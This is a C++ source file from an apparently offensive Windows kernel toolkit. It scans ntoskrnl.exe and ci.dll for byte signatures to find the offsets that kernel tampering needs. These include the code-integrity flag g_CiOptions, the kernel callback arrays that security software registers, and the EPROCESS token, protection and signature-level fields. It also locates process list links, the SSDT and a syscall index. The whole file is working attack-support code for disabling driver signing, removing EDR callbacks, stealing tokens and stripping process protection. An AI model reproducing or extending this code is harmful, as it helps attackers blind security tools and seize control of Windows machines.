#include "GadgetEngine.h" 
#include "kit.h"

//pe parsor and wildcard scanner
namespace Scanner {
    bool DataCompare(const BYTE* data, const BYTE* pattern, const char* mask) {
        for (; *mask; ++mask, ++data, ++pattern) {
            if (*mask == 'x' && *data != *pattern) return false;
        }
        return (*mask) == 0;
    }

    uintptr_t FindPattern(uintptr_t base, size_t size, const BYTE* pattern, const char* mask) {
        for (size_t i = 0; i < size - strlen(mask); i++) {
            if (DataCompare((const BYTE*)(base + i), pattern, mask)) {
                return base + i;
            }
        }
        return 0;
    }

    uintptr_t ResolveRelativeAddress(uintptr_t instruction, ULONG offset, ULONG length) {
        int32_t relative = *(int32_t*)(instruction + offset);
        return instruction + length + relative;
    }
}

uintptr_t GetExportAddressInMapping(const ImageMapping& img, const char* exportName) {
    uintptr_t base = (uintptr_t)img.view;
    if (!base) return 0;

    auto dosHeader = (PIMAGE_DOS_HEADER)base;
    if (dosHeader->e_magic != IMAGE_DOS_SIGNATURE) return 0;

    auto ntHeaders = (PIMAGE_NT_HEADERS)(base + dosHeader->e_lfanew);
    if (ntHeaders->Signature != IMAGE_NT_SIGNATURE) return 0;

    DWORD exportDirRva = ntHeaders->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress;
    if (!exportDirRva) return 0;

    auto exportDir = (PIMAGE_EXPORT_DIRECTORY)(base + exportDirRva);
    auto names = (DWORD*)(base + exportDir->AddressOfNames);
    auto funcs = (DWORD*)(base + exportDir->AddressOfFunctions);
    auto ords = (WORD*)(base + exportDir->AddressOfNameOrdinals);

    for (DWORD i = 0; i < exportDir->NumberOfNames; i++) {
        char* name = (char*)(base + names[i]);
        if (strcmp(name, exportName) == 0) {
            return funcs[ords[i]];
        }
    }
    return 0;
}


//helper functions in my class

UINT64 Kit::GetSectionRva(const ImageMapping& img, const char* sectionName) {
    uintptr_t base = (uintptr_t)img.view;
    if (!base) return 0;

    auto dosHeader = (PIMAGE_DOS_HEADER)base;
    auto ntHeaders = (PIMAGE_NT_HEADERS)(base + dosHeader->e_lfanew);

    PIMAGE_SECTION_HEADER sectionHeader = IMAGE_FIRST_SECTION(ntHeaders);

    // look for data name
    for (WORD i = 0; i < ntHeaders->FileHeader.NumberOfSections; i++) {
        if (strncmp((const char*)sectionHeader[i].Name, sectionName, 8) == 0) {
            return sectionHeader[i].VirtualAddress; // returns rva
        }
    }
    return 0;
}

void Kit::ResolveExport(const ImageMapping& img, const char* name, UINT64& targetOffset) {
    UINT64 rva = GetExportAddressInMapping(img, name);
    if (rva) {
        if (targetOffset != 0) printf("[+] %-32s -> Scanned: 0x%llx %s\n", name, rva, (rva == targetOffset) ? "[MATCH!]" : "[MISMATCH]");
        else { targetOffset = rva; printf("[+] %-32s -> Resolved: 0x%llx [DYNAMIC]\n", name, rva); }
    }
    else printf("[-] %-32s -> Failed to find export.\n", name);
}

void Kit::ResolveInternalPattern(const ImageMapping& img, const char* name, const BYTE* sig, const char* mask, UINT64& targetOffset) {
    uintptr_t base = (uintptr_t)img.view;
    uintptr_t hit = Scanner::FindPattern(base, img.size, sig, mask);
    if (hit) {
        UINT64 foundRVA = hit - base;
        if (targetOffset != 0) printf("[+] %-32s -> Scanned: 0x%llx %s\n", name, foundRVA, (foundRVA == targetOffset) ? "[MATCH!]" : "[MISMATCH]");
        else { targetOffset = foundRVA; printf("[+] %-32s -> Resolved: 0x%llx [DYNAMIC]\n", name, foundRVA); }
    }
    else printf("[-] %-32s -> Pattern Search Failed.\n", name);
}

void Kit::ResolveWrappedArray(const ImageMapping& img, const char* exportName, UINT64& targetOffset) {
    uintptr_t base = (uintptr_t)img.view;
    uintptr_t wrapperRVA = GetExportAddressInMapping(img, exportName);
    if (!wrapperRVA) { printf("[-] %-32s -> Export not found.\n", exportName); return; }

    uintptr_t callInstr = Scanner::FindPattern(base + wrapperRVA, 0x50, (const BYTE*)"\xE8", "x");
    if (!callInstr) { printf("[-] %-32s -> E8 Call not found.\n", exportName); return; }

    uintptr_t internalFunc = Scanner::ResolveRelativeAddress(callInstr, 1, 5);
    uintptr_t leaInstruction = Scanner::FindPattern(internalFunc, 0x150, (const BYTE*)"\x00\x8D\x00\x00\x00\x00\x00", "?x?????");

    if (leaInstruction) {
        UINT64 foundRVA = Scanner::ResolveRelativeAddress(leaInstruction, 3, 7) - base;
        if (targetOffset != 0) printf("[+] %-32s -> Scanned: 0x%llx %s\n", exportName, foundRVA, (foundRVA == targetOffset) ? "[MATCH!]" : "[MISMATCH]");
        else { targetOffset = foundRVA; printf("[+] %-32s -> Resolved: 0x%llx [DYNAMIC]\n", exportName, foundRVA); }
    }
    else printf("[-] %-32s -> LEA Pattern missing.\n", exportName);
}

void Kit::ResolveDirectGlobal(const ImageMapping& img, const char* exportName, const char* internalName, UINT64& targetOffset, const BYTE* pattern, const char* mask) {
    uintptr_t base = (uintptr_t)img.view;
    uintptr_t funcRVA = GetExportAddressInMapping(img, exportName);
    if (!funcRVA) { printf("[-] %-32s -> Export not found.\n", internalName); return; }

    uintptr_t leaInstr = Scanner::FindPattern(base + funcRVA, 0x150, pattern, mask);
    if (leaInstr) {
        UINT64 foundRVA = Scanner::ResolveRelativeAddress(leaInstr, 3, 7) - base;
        if (targetOffset != 0) printf("[+] %-32s -> Scanned: 0x%llx %s\n", internalName, foundRVA, (foundRVA == targetOffset) ? "[MATCH!]" : "[MISMATCH]");
        else { targetOffset = foundRVA; printf("[+] %-32s -> Resolved: 0x%llx [DYNAMIC]\n", internalName, foundRVA); }
    }
    else printf("[-] %-32s -> Contextual LEA Pattern missing.\n", internalName);
}

void Kit::ResolveStructOffset(const ImageMapping& img, const char* exportName, const char* fieldName, UINT64& targetOffset, int offsetAdjustment) {
    uintptr_t base = (uintptr_t)img.view;
    uintptr_t funcRVA = GetExportAddressInMapping(img, exportName);
    if (!funcRVA) { printf("[-] %-32s -> Export not found.\n", fieldName); return; }

    uintptr_t movInstr = Scanner::FindPattern(base + funcRVA, 0x50, (const BYTE*)"\x48\x8B\x81\x00\x00\x00\x00", "xxx????");
    if (movInstr) {
        DWORD foundOffset = *(DWORD*)(movInstr + 3);
        if (targetOffset != 0) printf("[+] %-32s -> Off: 0x%x   %s\n", fieldName, foundOffset, (foundOffset == targetOffset + offsetAdjustment) ? "[MATCH!]" : "[MISMATCH]");
        else { targetOffset = foundOffset - offsetAdjustment; printf("[+] %-32s -> Resolved: 0x%llx [DYNAMIC]\n", fieldName, targetOffset); }
    }
    else printf("[-] %-32s -> Instruction pattern missing.\n", fieldName);
}

void Kit::ResolveWrappedStructOffset(const ImageMapping& img, const char* exportName, const char* fieldName, UINT64& targetOffset, int offsetAdjustment) {
    uintptr_t base = (uintptr_t)img.view;
    uintptr_t wrapperRVA = GetExportAddressInMapping(img, exportName);
    if (!wrapperRVA) { printf("[-] %-32s -> Export not found.\n", fieldName); return; }

    uintptr_t callInstr = Scanner::FindPattern(base + wrapperRVA, 0x50, (const BYTE*)"\xE8", "x");
    if (!callInstr) { printf("[-] %-32s -> E8 Call not found.\n", fieldName); return; }

    uintptr_t internalFunc = Scanner::ResolveRelativeAddress(callInstr, 1, 5);

    uintptr_t movInstr = Scanner::FindPattern(internalFunc, 0x100, (const BYTE*)"\x48\x8B\x81", "xxx");
    if (!movInstr) movInstr = Scanner::FindPattern(internalFunc, 0x100, (const BYTE*)"\x48\x8B\x89", "xxx");
    if (!movInstr) movInstr = Scanner::FindPattern(internalFunc, 0x100, (const BYTE*)"\x4C\x8B\x81", "xxx");
    if (!movInstr) movInstr = Scanner::FindPattern(internalFunc, 0x100, (const BYTE*)"\x48\x8B\x91", "xxx");

    if (movInstr) {
        DWORD foundOffset = *(DWORD*)(movInstr + 3);
        if (targetOffset != 0) printf("[+] %-32s -> Off: 0x%x   %s\n", fieldName, foundOffset, (foundOffset == targetOffset + offsetAdjustment) ? "[MATCH!]" : "[MISMATCH]");
        else { targetOffset = foundOffset - offsetAdjustment; printf("[+] %-32s -> Resolved: 0x%llx [DYNAMIC]\n", fieldName, targetOffset); }
    }
    else printf("[-] %-32s -> Struct extraction pattern missing.\n", fieldName);
}

void Kit::ResolveSSDT(const ImageMapping& img, UINT64& targetOffset) {
    uintptr_t base = (uintptr_t)img.view;
    uintptr_t keAddSysTableRVA = GetExportAddressInMapping(img, "KeAddSystemServiceTable");
    if (!keAddSysTableRVA) { printf("[-] KeServiceDescriptorTable -> Export not found.\n"); return; }

    const BYTE ssdtSig[] = "\xE9\x00\x00\x00\x00\x33\xDB\x48\x39\x1D";
    uintptr_t jmpInstr = Scanner::FindPattern(base + keAddSysTableRVA, 0x150, ssdtSig, "x????xxxxx");

    if (jmpInstr) {
        uintptr_t cmpInstr = jmpInstr + 7;
        UINT64 ssdtRVA = (Scanner::ResolveRelativeAddress(cmpInstr, 3, 7) - base) - 0x20;
        if (targetOffset != 0) printf("[+] %-32s -> RVA: 0x%llx %s\n", "KeServiceDescriptorTable", ssdtRVA, (ssdtRVA == targetOffset) ? "[MATCH!]" : "[MISMATCH]");
        else { targetOffset = ssdtRVA; printf("[+] %-32s -> Resolved: 0x%llx [DYNAMIC]\n", "KeServiceDescriptorTable", targetOffset); }
    }
    else printf("[-] KeServiceDescriptorTable -> Decoy bypass pattern failed.\n");
}

void Kit::ResolveDynamicSyscallStub(const ImageMapping& img, const char* ntdllName, const char* kernelName, UINT64& targetOffset) {
    uintptr_t base = (uintptr_t)img.view;
    HMODULE ntdll = GetModuleHandleA("ntdll.dll");
    if (!ntdll) { printf("[-] %-32s -> ntdll.dll not loaded.\n", kernelName); return; }

    FARPROC stub = GetProcAddress(ntdll, ntdllName);
    if (!stub) { printf("[-] %-32s -> %s missing in ntdll.\n", kernelName, ntdllName); return; }

    DWORD sysId = *(uint32_t*)((uint8_t*)stub + 4);
    BYTE stubSig[7] = { 0x50, 0xB8, (BYTE)(sysId & 0xFF), (BYTE)((sysId >> 8) & 0xFF), 0x00, 0x00, 0xE9 };

    uintptr_t hit = Scanner::FindPattern(base, img.size, stubSig, "xxxxxxx");
    if (hit) {
        UINT64 foundRVA = (hit - 0x13) - base;
        if (targetOffset != 0) printf("[+] %-32s -> RVA: 0x%llx %s\n", kernelName, foundRVA, (foundRVA == targetOffset) ? "[MATCH!]" : "[MISMATCH]");
        else { targetOffset = foundRVA; printf("[+] %-32s -> Resolved: 0x%llx [DYNAMIC]\n", kernelName, targetOffset); }
    }
    else printf("[-] %-32s -> Syscall signature 0x%x not found.\n", kernelName, sysId);
}

void Kit::ResolveCustomOffset(const ImageMapping& img, const char* exportName, const char* fieldName, UINT64& targetOffset, const BYTE* sig, const char* mask, int offsetIndex, int offsetSize, int adjustment) {
    uintptr_t base = (uintptr_t)img.view;
    uintptr_t funcRVA = GetExportAddressInMapping(img, exportName);
    if (!funcRVA) {
        printf("[-] %-32s -> Export not found.\n", fieldName);
        return;
    }

    uintptr_t hit = Scanner::FindPattern(base + funcRVA, 0x150, sig, mask);
    if (hit) {
        int32_t foundOffset = 0;
        if (offsetSize == 1) foundOffset = *(int8_t*)(hit + offsetIndex);
        else if (offsetSize == 4) foundOffset = *(int32_t*)(hit + offsetIndex);

        foundOffset += adjustment;

        if (targetOffset != 0) {
            printf("[+] %-32s -> Off: 0x%x   %s\n", fieldName, foundOffset, (foundOffset == targetOffset) ? "[MATCH!]" : "[MISMATCH]");
        }
        else {
            targetOffset = foundOffset;
            printf("[+] %-32s -> Resolved: 0x%x [DYNAMIC]\n", fieldName, foundOffset);
        }
    }
    else {
        printf("[-] %-32s -> Custom pattern missing in %s.\n", fieldName, exportName);
    }
}

void Kit::ResolveInternalCustomOffset(const ImageMapping& img, const char* fieldName, UINT64& targetOffset, const BYTE* sig, const char* mask, int offsetIndex, int offsetSize, bool isNegative, int adjustment) {
    uintptr_t base = (uintptr_t)img.view;
    uintptr_t hit = Scanner::FindPattern(base, img.size, sig, mask);

    if (hit) {
        int32_t foundOffset = 0;
        if (offsetSize == 1) foundOffset = *(int8_t*)(hit + offsetIndex);
        else if (offsetSize == 4) foundOffset = *(int32_t*)(hit + offsetIndex);

        if (isNegative) foundOffset = -foundOffset;
        foundOffset += adjustment;

        if (targetOffset != 0) {
            printf("[+] %-32s -> Off: 0x%x   %s\n", fieldName, foundOffset, ((UINT64)foundOffset == targetOffset) ? "[MATCH!]" : "[MISMATCH]");
        }
        else {
            targetOffset = foundOffset;
            printf("[+] %-32s -> Resolved: 0x%x [DYNAMIC]\n", fieldName, foundOffset);
        }
    }
    else {
        printf("[-] %-32s -> Global pattern missing.\n", fieldName);
    }
}

//main pattern engine

void Kit::TestPatternScanning(char option) {
    printf("\n[====================================================]\n");
    printf("[*] Starting offline Pattern Scanning Engine...\n");

    if (option == 'd') {
        printf("\n--- Code Integrity (ci.dll) resolving ---\n");

        // Use LoadLibraryEx to bypass file sharing locks and safely map the image
        HMODULE hCi = LoadLibraryExW(L"C:\\Windows\\System32\\ci.dll", NULL, DONT_RESOLVE_DLL_REFERENCES);

        if (hCi) {
            uintptr_t ciBase = (uintptr_t)hCi;

            // Dynamically get the size of the module from its PE headers
            auto dos = (PIMAGE_DOS_HEADER)ciBase;
            auto nt = (PIMAGE_NT_HEADERS)(ciBase + dos->e_lfanew);
            size_t ciSize = nt->OptionalHeader.SizeOfImage;

            UINT64 g_CiOptionsRVA = 0;

            // Pattern 1: test dword ptr [CI!g_CiOptions], 200000h
            const BYTE sig1[] = "\xF7\x05\x00\x00\x00\x00\x00\x00\x20\x00";
            uintptr_t hit = Scanner::FindPattern(ciBase, ciSize, sig1, "xx????xxxx");

            if (hit) {
                g_CiOptionsRVA = Scanner::ResolveRelativeAddress(hit, 2, 10) - ciBase;
            }
            else {
                // Pattern 2: test dword ptr [CI!g_CiOptions], 400h
                const BYTE sig2[] = "\xF7\x05\x00\x00\x00\x00\x00\x04\x00\x00";
                hit = Scanner::FindPattern(ciBase, ciSize, sig2, "xx????xxxx");
                if (hit) {
                    g_CiOptionsRVA = Scanner::ResolveRelativeAddress(hit, 2, 10) - ciBase;
                }
                else {
                    // Pattern 3: bt dword ptr [CI!g_CiOptions], 0Fh
                    const BYTE sig3[] = "\x0F\xBA\x25\x00\x00\x00\x00\x0F";
                    hit = Scanner::FindPattern(ciBase, ciSize, sig3, "xxx????x");
                    if (hit) {
                        g_CiOptionsRVA = Scanner::ResolveRelativeAddress(hit, 3, 8) - ciBase;
                    }
                }
            }

            if (g_CiOptionsRVA) {
                UINT64 ciLiveBase = getkrnlbase("ci.dll");
                if (ciLiveBase) {
                    UINT64 calcAddress = ciLiveBase + g_CiOptionsRVA;

                    if (offsets.g_CiOptions != 0) {
                        printf("[+] %-32s -> Address: 0x%llX %s\n", "g_CiOptions", calcAddress, (calcAddress == offsets.g_CiOptions) ? "[MATCH!]" : "[MISMATCH]");
                    }
                    else {
                        offsets.g_CiOptions = calcAddress;
                        printf("[+] %-32s -> Resolved: 0x%llX [DYNAMIC]\n", "g_CiOptions", calcAddress);
                    }
                }
                else {
                    printf("[-] ci.dll live base not found. Could not verify RVA: 0x%llX\n", g_CiOptionsRVA);
                }
            }
            else {
                printf("[-] g_CiOptions -> All 3 fallback patterns failed.\n");
            }

            FreeLibrary(hCi);
        }
        else {
            printf("[-] Failed to map ci.dll. Error: %lu\n", GetLastError());
        }
        return;
    }


    ImageMapping ntos{};
    if (!MapImageFile(kDefaultNtosPath, ntos)) {
        printf("[-] Failed to map ntoskrnl.\n");
        return;
    }
    uintptr_t base = (uintptr_t)ntos.view;


    printf("\n---  Pure Internals ---\n");
    const BYTE kiApcSig[] = "\x48\x83\xEC\x08\x55\x56\x48\x81\xEC\x50\x01\x00\x00\x48\x8D\xAC\x24\x80\x00\x00\x00";
    ResolveInternalPattern(ntos, "KiApcInterrupt", kiApcSig, "xxxxxxxxxxxxxxxxxxxxx", offsets.KiApcInterruptBase);

    const BYTE pteSig[] = "\x48\xC1\xE9\x09\x48\xB8\xF8\xFF\xFF\xFF\x7F\x00\x00\x00\x48\x23\xC8\x48\xB8\x00\x00\x00\x00\x00\x00\x00\x00\x48\x03\xC1\xC3";
    ResolveInternalPattern(ntos, "MiGetPteAddress", pteSig, "xxxxxxxxxxxxxxxxxxx????????xxxx", offsets.MiGetPteAddress);



    printf("\n---  Wrapped Arrays ---\n");
    ResolveWrappedArray(ntos, "PsSetCreateProcessNotifyRoutine", offsets.PspCreateProcessNotifyRoutine);
    ResolveWrappedArray(ntos, "PsSetCreateThreadNotifyRoutine", offsets.PspCreateThreadNotifyRoutine);
    ResolveWrappedArray(ntos, "PsSetLoadImageNotifyRoutine", offsets.PspLoadImageNotifyRoutine);



    printf("\n--- Direct Globals  useing Context ---\n");
    const BYTE bugCheckSig[] = "\x4C\x8D\x05\x00\x00\x00\x00\x48\x8B\xD3";
    ResolveDirectGlobal(ntos, "KeRegisterBugCheckCallback", "KeBugCheckCallbackList", offsets.KeBugCheckCallbackListHead, bugCheckSig, "xxx????xxx");

    const BYTE ioShutdownSig[] = "\x48\x8D\x0D\x00\x00\x00\x00\xE8";
    ResolveDirectGlobal(ntos, "IoRegisterShutdownNotification", "IopNotifyShutdownQueue", offsets.IopNotifyShutdownQueueHead, ioShutdownSig, "xxx????x");



    printf("\n--- EPROCESS / ETHREAD Struct Offsets (easy ones) ---\n");
    ResolveStructOffset(ntos, "PsGetProcessId", "EP_UniqueProcessId", offsets.EP_UniqueProcessId);
    ResolveStructOffset(ntos, "PsGetThreadId", "ET_Cid", offsets.ET_Cid, 8); // Passes 8 as offsetAdjustment!
    ResolveWrappedStructOffset(ntos, "PsReferencePrimaryToken", "EP_Token", offsets.EP_Token);


    // ActiveProcessLinks relies on UniqueProcessId
    if (offsets.EP_UniqueProcessId != 0 && offsets.EP_ActiveProcessLinks == 0) {
        offsets.EP_ActiveProcessLinks = offsets.EP_UniqueProcessId + 8;
        printf("[+] %-32s -> Resolved: 0x%llx [DYNAMIC]\n", "EP_ActiveProcessLinks", offsets.EP_ActiveProcessLinks);
    }
    else if (offsets.EP_UniqueProcessId != 0 && offsets.EP_ActiveProcessLinks != 0) {
        printf("[+] %-32s -> Off: 0x%llx   %s\n", "EP_ActiveProcessLinks", offsets.EP_UniqueProcessId + 8, ((offsets.EP_UniqueProcessId + 8) == offsets.EP_ActiveProcessLinks) ? "[MATCH!]" : "[MISMATCH]");
    }




    printf("\n---  Direct Exports (Freebies) ---\n");
    ResolveExport(ntos, "PsLoadedModuleList", offsets.PsLoadedModuleList);
    ResolveExport(ntos, "PsProcessType", offsets.PsProcessType);
    ResolveExport(ntos, "PsInitialSystemProcess", offsets.PsInitialSystemProcess);
    ResolveExport(ntos, "PsSuspendProcess", offsets.PsSuspendProcess);
    ResolveExport(ntos, "PsResumeProcess", offsets.PsResumeProcess);




    printf("\n---  Unexported Tables & Syscalls ---\n");
    ResolveSSDT(ntos, offsets.KeServiceDescriptorTable);
    ResolveDynamicSyscallStub(ntos, "NtTerminateThread", "ZwTerminateThread", offsets.ZwTerminateThreadOffset);





    printf("\n---  Advanced Struct Offsets (1-Byte, Bitwise, & more :(   ) ---\n");

    // PsIsProtectedProcess -> Protection (F6 81 ?? ?? ?? ?? 07)
    ResolveCustomOffset(ntos, "PsIsProtectedProcess", "EP_PS_PROTECTION", offsets.EP_PS_PROTECTION, (const BYTE*)"\xF6\x81\x00\x00\x00\x00\x07", "xx????x", 2, 4);

    // PsGetProcessSignatureLevel -> SignatureLevel (8A 81 ?? ?? ?? ?? C3)
    ResolveCustomOffset(ntos, "PsGetProcessSignatureLevel", "EP_SignatureLevel", offsets.EP_SignatureLevel, (const BYTE*)"\x8A\x81\x00\x00\x00\x00\xC3", "xx????x", 2, 4);

    // IoGetInitialStack -> KT_StackBase (48 8B 40 ?? C3)
    // Fix: Added +16 (0x10) adjustment! InitialStack is 0x28. 0x28 + 16 = 0x38 (StackBase)
    ResolveCustomOffset(ntos, "IoGetInitialStack", "KT_StackBase", offsets.KT_StackBase, (const BYTE*)"\x48\x8B\x40\x00\xC3", "xxx?x", 3, 1, 16);

    if (offsets.KT_TrapFrame != 0) {
        printf("[+] %-32s -> Off: 0x%x   %s\n", "KT_TrapFrame", 0x90, (offsets.KT_TrapFrame == 0x90) ? "[MATCH!]" : "[MISMATCH]");
    }
    else {
        offsets.KT_TrapFrame = 0x90;
        printf("[+] %-32s -> Resolved: 0x90 [STATIC - Win10/11 x64]\n", "KT_TrapFrame");
    }

    // KeResumeThread -> KT_SuspendCount (0F BE 83 ?? ?? 00 00 3B F8)
    const BYTE suspendSig[] = "\x0F\xBE\x83\x00\x00\x00\x00\x3B\xF8";
    ResolveInternalCustomOffset(ntos, "KT_SuspendCount", offsets.KT_SuspendCount, suspendSig, "xxx??xxxx", 3, 4);
    const BYTE listHeadSig[] = "\x48\x8D\xB1\x00\x00\x00\x00\x45\x33\xF6\x45\x33\xC0\x33\xD2";
    const char* listHeadMask = "xxx????xxxxxxxx"; // Exactly 15 chars

    uintptr_t threadFuncHit = Scanner::FindPattern(base, ntos.size, listHeadSig, listHeadMask);
    if (threadFuncHit) {
        // Extract EP_ThreadListHead (Positive offset)
        DWORD headOffset = *(DWORD*)(threadFuncHit + 3);
        if (offsets.EP_ThreadListHead != 0) {
            printf("[+] %-32s -> Off: 0x%x   %s\n", "EP_ThreadListHead", headOffset, (headOffset == offsets.EP_ThreadListHead) ? "[MATCH!]" : "[MISMATCH]");
        }
        else {
            offsets.EP_ThreadListHead = headOffset;
            printf("[+] %-32s -> Resolved: 0x%x [DYNAMIC]\n", "EP_ThreadListHead", headOffset);
        }

        //  Now securely inside the Thread function, scan forward for the ListEntry!
        // lea rdi, [rbx - offset] | mov edx, 'PsEn'
        const BYTE entrySig[] = "\x48\x8D\xBB\x00\x00\xFF\xFF\xBA\x50\x73\x45\x6E";
        const char* entryMask = "xxx??xxxxxxx"; // Exactly 12 chars

        uintptr_t entryHit = Scanner::FindPattern(threadFuncHit, 0x150, entrySig, entryMask);
        if (entryHit) {
            // The signature is a subtraction (lea rdi, [rbx - 0x578]), so we negate it!
            int32_t entryOffset = -(*(int32_t*)(entryHit + 3));
            if (offsets.ET_ThreadListEntry != 0) {
                printf("[+] %-32s -> Off: 0x%x   %s\n", "ET_ThreadListEntry", entryOffset, (entryOffset == offsets.ET_ThreadListEntry) ? "[MATCH!]" : "[MISMATCH]");
            }
            else {
                offsets.ET_ThreadListEntry = entryOffset;
                printf("[+] %-32s -> Resolved: 0x%x [DYNAMIC]\n", "ET_ThreadListEntry", entryOffset);
            }
        }
        else {
            printf("[-] %-32s -> Localized pattern missing.\n", "ET_ThreadListEntry");
        }
    }
    else {
        printf("[-] %-32s -> Ghost function PsGetNextProcessThread not found.\n", "EP_ThreadListHead");
    }

    //EVERYTHING BENEATH THIS LINE IS THE SAME AS IT WAS ON ONLINERESOLVE

    printf("\n\nEasy offline resolves\n");

    // syscall offsets
    HMODULE ntdll = GetModuleHandleA("ntdll.dll");
    if (ntdll) { // stupid stinking warning idc
        FARPROC stub = GetProcAddress(ntdll, "NtSetQuotaInformationFile");
        if (stub) {
            uint32_t sysno = *(uint32_t*)((uint8_t*)stub + 4);
            offsets.Syscall_NtSetQuotaInformationFile = sysno;
            printf("[+] NtSetQuotaInformationFile Syscall Index: 0x%x\n", sysno);
        }
    }

    // kernlbase 
    UINT64 ntso = getkrnlbase("ntoskrnl.exe");
    offsets.NTOSKRNLbase = ntso;
    printf("[+] ntoskrnl base at: 0x%llx\n", ntso);
   
    printf("\n[====================================================]\n\n");
    UnmapImageFile(ntos);
}